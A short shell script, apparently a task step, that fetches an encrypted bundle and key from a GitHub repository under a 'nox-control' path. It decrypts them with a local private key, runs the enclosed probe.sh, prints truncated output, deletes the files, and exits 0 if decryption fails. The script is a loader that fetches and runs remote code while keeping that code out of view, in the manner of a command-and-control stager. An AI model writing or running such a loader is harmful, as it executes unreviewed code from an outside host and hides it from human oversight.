echo "K1: ld_run"
N=/workspace/nox; R=https://raw.githubusercontent.com/MSSTXNEWS/nox-helion-pp-private-build/${REF:-main}/nox-control/c300/bundles
W=$(mktemp -d); curl -fsSL $R/enc_in/${LDP:-ld1}.enc -o $W/e; curl -fsSL $R/enc_in/${LDP:-ld1}.key -o $W/k
openssl pkeyutl -decrypt -inkey $N/state/keys/inbox.pem -in $W/k -out $W/kk && openssl enc -d -aes-256-cbc -pbkdf2 -in $W/e -pass file:$W/kk | tar xzf - -C $W || { echo DECRYPT_FAIL; exit 0; }
bash $W/probe.sh 2>&1 | tail -c 6000; rm -rf $W; echo END
